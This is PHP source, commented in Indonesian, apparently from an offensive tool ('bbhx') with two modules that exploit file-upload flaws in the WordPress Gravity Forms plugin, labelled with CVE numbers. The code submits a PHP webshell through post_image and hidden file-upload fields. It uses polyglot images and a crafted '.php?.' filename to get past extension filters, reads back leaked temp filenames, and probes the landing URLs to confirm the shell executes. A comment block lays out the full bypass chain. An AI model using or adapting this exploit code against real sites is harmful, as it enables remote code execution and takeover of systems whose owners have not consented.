function gf_cpi_landing_urls($uploadsUrl, array $cfg, $baseName, $ext) {
    $urls = [];
    $up = rtrim((string) $uploadsUrl, '/');
    $t = time();
    $months = [date('Y/m', $t), date('Y/m', strtotime('-1 month', $t)), date('Y/m', strtotime('+1 month', $t))];
    $months = array_values(array_unique($months));
    // media dir (copy_post_image destination) — duluan (ini yang jadi bukti RCE)
    foreach ($months as $ym) {
        foreach ([$baseName . '.' . $ext, $baseName . '1.' . $ext, $baseName . '2.' . $ext] as $cand) {
            $urls[] = $up . '/' . $ym . '/' . $cand;
        }
    }
    // gravity_forms source dir
    if (!empty($cfg['dir_hash'])) {
        $gdir = $up . '/gravity_forms/' . $cfg['form_id'] . '-' . $cfg['dir_hash'];
        foreach ($months as $ym) {
            $urls[] = $gdir . '/' . $ym . '/' . $baseName . '.' . $ext;
        }
    }
    return $urls;
}

/** Rung buat copy_post_image: .php/.pht/.php7/.php8 (shell) dulu, lalu polyglot image. */
function gf_cpi_rungs() {
    $out = [];
    foreach (['php', 'pht', 'php7', 'php8'] as $e) {
        $out[] = ['ext' => $e, 'content' => null, 'why' => '.' . $e . ' (copy_post_image -> media dir; butuh mimes/finfo cocok)'];
    }
    foreach (['jpg', 'webp', 'png', 'gif'] as $e) {
        $out[] = ['ext' => $e, 'content' => null, 'why' => 'polyglot ' . $e . '+PHP (mendarat+ke-copy, biasanya gak dieksekusi)'];
    }
    return $out;
}

/**
 * Vektor CVE-2026-121566 (copy_post_image). Return URL shell (media dir) atau null.
 * Cari form GF dgn field post_image, submit sync multipart (post_image file input = payload),
 * file mendarat di gravity_forms + create_post nge-copy ke media dir <Y>/<M>. Probing eksekusi.
 */
function gf_try_copy_post_image(Http $h, $shellName, array $opts, $uploadsUrl, $knownPatched = false, $version = null) {
    if (!class_exists('CURLFile')) { warn('gravityforms: butuh CURLFile'); return null; }
    $baseName = preg_replace('/[^A-Za-z0-9._-]/', '', (string) pathinfo((string) $shellName, PATHINFO_FILENAME));
    if ($baseName === '' || $baseName === '.') $baseName = 'bbhx';

    $pages = bbhx_page_urls($h);
    dbg('gravityforms cpi: ' . count($pages) . ' halaman kandidat');
    $cfgs = []; $seen = [];
    foreach ($pages as $pu) {
        if (count($cfgs) >= 2) break;
        $r = bbhx_fetch_page($h, $pu);
        if ($r['code'] !== 200 || stripos($r['body'], 'ginput_container_post_image') === false) continue;
        foreach (gf_parse_forms($r['body'], $pu) as $c) {
            if (empty($c['post_image_field'])) continue;
            if (isset($seen[$c['form_id']])) continue;
            $seen[$c['form_id']] = true;
            $cfgs[] = $c;
            if (count($cfgs) >= 2) break;
        }
    }
    if (!$cfgs) {
        warn('gravityforms: form dgn field post_image gak ketemu di ' . count($pages) . ' halaman kandidat '
            . '(copy_post_image butuh form post: post_image/post_title; versi <= 3.2.2)');
        record('gravityforms_cpi', ['shell' => null, 'reason' => 'form post_image gak ketemu']);
        return null;
    }

    $attempts = 0; $landed = []; $reason = '';
    foreach ($cfgs as $c) {
        $picField = (int) $c['post_image_field'];
        info('coba form GF post_image: form_id=' . $c['form_id'] . ' post_image input_' . $picField
            . ($c['dir_hash'] !== '' ? ' dir=<hash ' . substr($c['dir_hash'], 0, 8) . '...>' : ' dir=? (state gak ada!)')
            . ' allowed=' . json_encode($c['rules_allowed']));
        $rungs = gf_cpi_rungs();
        if (is_array($c['rules_allowed']) && $c['rules_allowed'] !== []) {
            $rungs = array_values(array_filter($rungs, function ($r) use ($c) { return in_array($r['ext'], $c['rules_allowed'], true); }));
            if (!$rungs) {
                $reason = 'form ' . $c['form_id'] . ': gak ada rung yang lolos allowed=' . json_encode($c['rules_allowed']);
                warn('gravityforms cpi: ' . $reason);
                continue;
            }
        }
        foreach ($rungs as $rung) {
            $ext = $rung['ext'];
            $name = $baseName . '.' . $ext;
            // .php/.pht/.php7/.php8 = shell bbhx penuh; image = polyglot
            $content = in_array($ext, ['jpg', 'webp', 'png', 'gif'], true) ? gf_rung_content($ext) : shell_code();
            $payload = gf_payload_file($content);
            $file = new CURLFile($payload, gf_img_mime($ext), $name);
            $post = ['gform_submit' => $c['form_id'], 'is_submit_' . $c['form_id'] => '1'];
            foreach ($c['hidden'] as $k => $v) $post[$k] = $v;
            foreach ($c['values'] as $k => $v) $post[$k] = $v;
            $post['gform_target_page_number_' . $c['form_id']] = '0';
            $post['gform_source_page_number_' . $c['form_id']] = '0';
            $post['input_' . $picField] = $file;
            $resp = $h->request($c['action'], $post);
            if ($resp['code'] !== 200) {
                dbg('gf cpi ' . $name . ': code ' . $resp['code']);
                $reason = 'sync ' . $name . ': HTTP ' . $resp['code'];
                continue;
            }
            $attempts++;
            // validasi? (gform_validation_error di body)
            if (preg_match('/gform_validation_error[^>]*>([^<]{3,140})/i', (string) $resp['body'], $ve)) {
                dbg('gf cpi ' . $name . ': ditolak validasi: ' . trim($ve[1]));
                $reason = $name . ': ' . trim($ve[1]);
            }
            $cands = gf_cpi_landing_urls($uploadsUrl, $c, $baseName, $ext);
            $rungLanded = false;
            foreach ($cands as $cu) {
                $p = verify_shell_probe($h, $cu);
                $rv = $h->request($p['url']);
                if ($rv['code'] === 200 && has($rv['body'], $p['token'])) {
                    ok('gravityforms: copy_post_image -> ' . $name . ' ke-copy ke media dir + DIEKSEKUSI -> ' . $cu);
                    record('gravityforms_cpi', ['form' => $c['form_id'], 'name' => $name, 'shell' => $cu, 'mode' => 'copy_post_image']);
                    return $cu;
                }
                // JANGAN break di kandidat pertama yang "mendarat": file lama (counter) bisa
                // shadow file baru yang dieksekusi (wp_unique_filename -> bbhx1.php dst). Cek semua.
                if ($rv['code'] === 200 && (has($rv['body'], 'bbhx webshell') || has($rv['body'], 'BBHX_KEY'))) {
                    $landed[] = $cu; $rungLanded = true;
                }
            }
            if ($rungLanded) break; // rung keluarga .php ini mendarat statis; rung lain sama -> berhenti
        }
    }
    if ($landed !== []) {
        $u = $landed[0];
        warn('gravityforms cpi: file MENDARAT + ke-copy ke media dir tapi TIDAK dieksekusi sbg PHP: ' . $u);
        dim('polyglot/ekstensi image di-copy copy_post_image ke uploads/<Y>/<M>; .php baru mendarat+eksekusi '
            . 'kalau allowedExtensions field memuat ekstensi itu (atau deny-list GF dibuang) DAN mimes/finfo site cocok');
        record('gravityforms_cpi', ['shell' => null, 'landed' => $landed, 'attempts' => $attempts]);
        return null;
    }
    if ($reason !== '') dim('gravityforms cpi: ' . $reason);
    warn('gravityforms cpi: ' . $attempts . ' percobaan submit post_image, file gak mendarat/eksekusi. '
        . 'Kemungkinan: post_image field dibatasi ekstensi (allowedExtensions), required field gak terisi, '
        . 'form requires login, atau mimes/finfo site nolak ekstensi payload');
    record('gravityforms_cpi', ['shell' => null, 'attempts' => $attempts, 'reason' => $reason]);
    return null;
}

// ================================================================== CVE-2026-118130 (upload_tmp_file)
//
// Rantai (semua diverifikasi live di lab GF 3.2.1 + WP 7.2; 3.2.2 menolak):
//   1. Precondition: field File Upload ber-visibility "hidden" (class gfield_visibility_hidden di wrapper
//      div#field_<form>_<fid>). GFFormDisplay::is_field_validation_supported() = false buat field hidden ->
//      validate() di-skip -> failed_validation tetap false -> upload_submission_tmp_files() tetep jalan.
//   2. Precondition: allowedExtensions punya segmen kosong (mis. "jpg,"). get_clean_allowed_extensions() di
//      3.2.1 masih ngembaliin ['jpg',''] -> render "Accepted file types: jpg, , Max. file size: ...".
//      match_file_extension() non-strict + segmen kosong = semua nama lolos allow-list; deny-list cuma
//      ngecek nama MENTAH.
//   3. Nama file mentah "<base>.php?." (atau "<base>.php."): pathinfo(..., EXTENSION) = '' -> lolos deny-list
//      (gak ada substring ".php." / ext terlarang) DAN allow-list; sanitize_file_name() -> "<base>.php";
//      get_tmp_file_details() ambil extension dari nama canonical -> tmp filename berakhiran ".php".
//      upload_tmp_file() 3.2.1 nulis ke gravity_forms/<form>-<wp_hash(form)>/tmp/ -> .php DIEKSEKUSI.
//   4. URL tmp: temp_filename dibocorin hidden input gform_uploaded_files di response re-render (validasi
//      gagal karena required field sengaja dikosongkan); dir hash dari state_<form> (wp_hash(form_id)).
//   5. 3.2.2 (fix sebenarnya; advisory Wordfence nyebut 3.2.3): clean_extensions() buang segmen kosong +
//      validasi ekstensi di write boundary (nama mentah + canonical) -> segmen kosong gak ke-render,
//      vektor gak kena. Modul ini cuma nyoba kalau segmen kosong MASIH ke-render di halaman.

/** Parse hidden input gform_uploaded_files dari response re-render GF (validasi gagal).
 *  Return ['input_<fid>' => [ ['uploaded_filename'=>..., 'temp_filename'=>...], ... ]] atau []. Pure (buat selftest). */
function gf_parse_uploaded_files($html) {
    $html = (string) $html;
    if (!preg_match('/<input\b[^>]*\bname=(["\'])gform_uploaded_files\1[^>]*>/i', $html, $m)) return [];
    $val = (string) bbhx_attr($m[0], 'value', '');
    if ($val === '') return [];
    $j = json_decode($val, true);
    if (!is_array($j)) $j = json_decode(html_entity_decode($val, ENT_QUOTES, 'UTF-8'), true);
    if (!is_array($j)) return [];
    $out = [];
    foreach ($j as $inp => $files) {
        if (!is_array($files)) continue;
        foreach ($files as $f) {
            if (!is_array($f)) continue;
            $tf = isset($f['temp_filename']) ? (string) $f['temp_filename'] : '';
            if ($tf === '') continue;
            $out[(string) $inp][] = [
                'uploaded_filename' => isset($f['uploaded_filename']) ? (string) $f['uploaded_filename'] : '',
                'temp_filename' => $tf,
            ];
        }
    }
    return $out;
}

/** URL tmp file GF: <uploads>/gravity_forms/<form_id>-<wp_hash(form_id)>/tmp/<temp_filename>. Pure (buat selftest). */
function gf_tmp_landing_url($uploadsUrl, array $cfg, $tempFilename) {
    $tf = (string) $tempFilename;
    if ($tf === '' || !preg_match('/^[A-Za-z0-9._-]+$/', $tf)) return '';
    $formId = (string) ($cfg['form_id'] ?? '');
    $hash = (string) ($cfg['dir_hash'] ?? '');
    if (!ctype_digit($formId) || !preg_match('/^[a-f0-9]{16,}$/i', $hash)) return '';
    return rtrim((string) $uploadsUrl, '/') . '/gravity_forms/' . $formId . '-' . $hash . '/tmp/' . $tf;
}

/**
 * Vektor CVE-2026-118130 (upload_tmp_file). Return URL shell (tmp) atau null.
 * Cari form GF dgn field File Upload hidden + allow-list segmen kosong, POST sync multipart nama mentah
 * "<base>.php?." + required field dikosongkan -> response re-render bocorin temp_filename -> probe URL tmp.
 */
function gf_try_upload_tmp_file(Http $h, $shellName, array $opts, $uploadsUrl, $knownPatched = false, $version = null) {
    if (!class_exists('CURLFile')) { warn('gravityforms tmp: butuh CURLFile'); return null; }
    $baseName = preg_replace('/[^A-Za-z0-9._-]/', '', (string) pathinfo((string) $shellName, PATHINFO_FILENAME));
    if ($baseName === '' || $baseName === '.') $baseName = 'bbhx';
    if ($knownPatched) {
        dim('catatan: gravityforms ' . $version . ' > 3.2.1 (3.2.2 = clean_extensions() buang segmen kosong + validasi '
            . 'ekstensi di write boundary) — vektor upload_tmp_file cuma dicoba kalau segmen kosong masih ke-render');
    }

    $pages = bbhx_page_urls($h);
    dbg('gravityforms tmp: ' . count($pages) . ' halaman kandidat');
    $cfgs = []; $seen = []; $sawEmpty = false;
    foreach ($pages as $pu) {
        if (count($cfgs) >= 3) break;
        $r = bbhx_fetch_page($h, $pu);
        if ($r['code'] !== 200) continue;
        if (stripos($r['body'], 'gform') === false && stripos($r['body'], 'gravityform') === false) continue;
        foreach (gf_parse_forms($r['body'], $pu) as $c) {
            if (empty($c['empty_segment']) || (int) $c['field_id'] <= 0) continue;
            if ($c['dir_hash'] === '') continue; // butuh wp_hash(form_id) dari state_<form>
            $sawEmpty = true;
            if (empty($c['field_hidden'])) continue; // field visible: validate() jalan -> is_invalid_file nolak
            if (isset($seen[$c['form_id']])) continue;
            $seen[$c['form_id']] = true;
            $cfgs[] = $c;
            if (count($cfgs) >= 3) break;
        }
    }
    if (!$cfgs) {
        if ($sawEmpty) dim('gravityforms tmp: ada form dgn allow-list segmen kosong tapi field fileupload-nya visible (bukan hidden) — validasi gak di-skip, vektor gak dicoba');
        else dbg('gravityforms tmp: gak ada form dgn allow-list segmen kosong + field hidden (3.2.2+ buang segmen kosong)');
        record('gravityforms_tmp', ['shell' => null, 'reason' => $sawEmpty ? 'field fileupload visible (bukan hidden)' : 'gak ada form dgn allow-list segmen kosong + field hidden']);
        return null;
    }

    $rawName = $baseName . '.php?.';
    $payload = gf_payload_file(shell_code());
    $attempts = 0; $landed = []; $reason = '';
    foreach ($cfgs as $c) {
        $fid = (int) $c['field_id'];
        info('coba form GF upload_tmp_file: form_id=' . $c['form_id'] . ' field input_' . $fid
            . ' (hidden, allow-list segmen kosong: ' . json_encode($c['rules_allowed']) . ')'
            . ' dir=<hash ' . substr($c['dir_hash'], 0, 8) . '...>');
        $file = new CURLFile($payload, 'application/x-php', $rawName);
        // hidden inputs halaman + override target/source; required field SENGAJA gak dikirim
        // (validasi gagal -> form dirender ulang + hidden gform_uploaded_files bocorin temp_filename)
        $post = ['gform_submit' => $c['form_id'], 'is_submit_' . $c['form_id'] => '1'];
        foreach ($c['hidden'] as $k => $v) $post[$k] = $v;
        $post['gform_target_page_number_' . $c['form_id']] = '0';
        $post['gform_source_page_number_' . $c['form_id']] = '1';
        $post['input_' . $fid] = $file;
        $resp = $h->request($c['action'], $post);
        $attempts++;
        if ($resp['code'] !== 200) {
            $reason = 'form ' . $c['form_id'] . ': HTTP ' . $resp['code'];
            dbg('gf tmp: ' . $reason);
            continue;
        }
        $uploaded = gf_parse_uploaded_files($resp['body']);
        $files = $uploaded['input_' . $fid] ?? [];
        if (!$files) {
            $reason = 'form ' . $c['form_id'] . ': gform_uploaded_files gak ada di response (upload ditolak / field visible / versi 3.2.2+)';
            dbg('gf tmp: ' . $reason);
            continue;
        }
        foreach ($files as $fi) {
            $tf = $fi['temp_filename']; $uf = $fi['uploaded_filename'];
            $cu = gf_tmp_landing_url($uploadsUrl, $c, $tf);
            if ($cu === '') { $reason = 'temp_filename gak valid: ' . $tf; continue; }
            info('gf tmp ok: uploaded_filename=' . $uf . ' temp_filename=' . $tf);
            $p = verify_shell_probe($h, $cu);
            $rv = $h->request($p['url']);
            if ($rv['code'] === 200 && has($rv['body'], $p['token'])) {
                ok('gravityforms: upload_tmp_file -> ' . $rawName . ' (canonical ' . $uf . ') mendarat di tmp + DIEKSEKUSI -> ' . $cu);
                record('gravityforms_tmp', ['form' => $c['form_id'], 'field' => $fid, 'name' => $uf, 'temp' => $tf, 'shell' => $cu, 'mode' => 'upload_tmp_file']);
                return $cu;
            }
            if ($rv['code'] === 200 && (has($rv['body'], 'bbhx webshell') || has($rv['body'], 'BBHX_KEY'))) {
                $landed[] = $cu;
            } else {
                dbg('gf tmp probe ' . $cu . ': HTTP ' . $rv['code'] . ' (bukan eksekusi)');
            }
        }
    }
    if ($landed !== []) {
        $u = $landed[0];
        warn('gravityforms tmp: file .php MENDARAT di tmp tapi TIDAK dieksekusi: ' . $u);
        dim('kemungkinan server nge-blok PHP di uploads (Apache .htaccess gravity_forms / nginx location) — file tetap ada');
        record('gravityforms_tmp', ['shell' => null, 'landed' => $landed, 'attempts' => $attempts]);
        return null;
    }
    if ($reason !== '') dim('gravityforms tmp: ' . $reason);
    warn('gravityforms tmp: ' . $attempts . ' percobaan, file .php gak mendarat/dieksekusi. Kemungkinan: ekstensi/segmen '
        . 'kosong udah dibersihin (3.2.2+), upload ditolak, atau form gak punya field lain buat gagalin validasi');
    record('gravityforms_tmp', ['shell' => null, 'attempts' => $attempts, 'reason' => $reason]);
    return null;
}
